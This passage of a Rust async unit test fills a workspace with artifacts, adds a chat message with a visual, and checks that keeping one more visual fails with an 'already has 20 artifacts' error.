                    actions: Vec::new(),
                    refresh: WorkspaceArtifactRefreshV1 { on_open: false, interval_seconds: None },
                },
                WorkspaceArtifactWriteOptions::default(),
            )
            .await
            .unwrap();
    }
    let mut msgs = BTreeMap::new();
    msgs.insert("m-1".to_owned(), vec![chat_visual("One more", None)]);
    f.chats.lock().unwrap().insert(
        "chat-1".to_owned(),
        ChatEntry {
            chat: WorkspaceArtifactChatMeta { workspace_id: Some("ws1".to_owned()), bot_id: None, owner: None },
            messages: msgs,
        },
    );
    assert!(
        f.handlers.keep_visual("chat-1", "m-1", "visual-1").await.unwrap_err().contains("already has 20 artifacts")
    );
}
